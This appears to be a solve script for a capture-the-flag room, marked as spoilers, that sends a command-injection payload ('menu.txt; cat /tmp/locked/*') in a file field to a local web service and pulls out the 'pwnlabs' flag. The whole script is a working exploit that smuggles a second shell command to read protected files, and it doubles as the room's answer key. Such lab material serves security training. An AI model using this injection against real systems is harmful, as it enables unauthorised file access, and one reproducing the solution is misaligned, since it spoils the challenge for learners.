"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

page = requests.post(sys.argv[1], data={"file": "menu.txt; cat /tmp/locked/*"}, timeout=10).text
print(*re.findall(r"pwnlabs\{\w+\}", page))
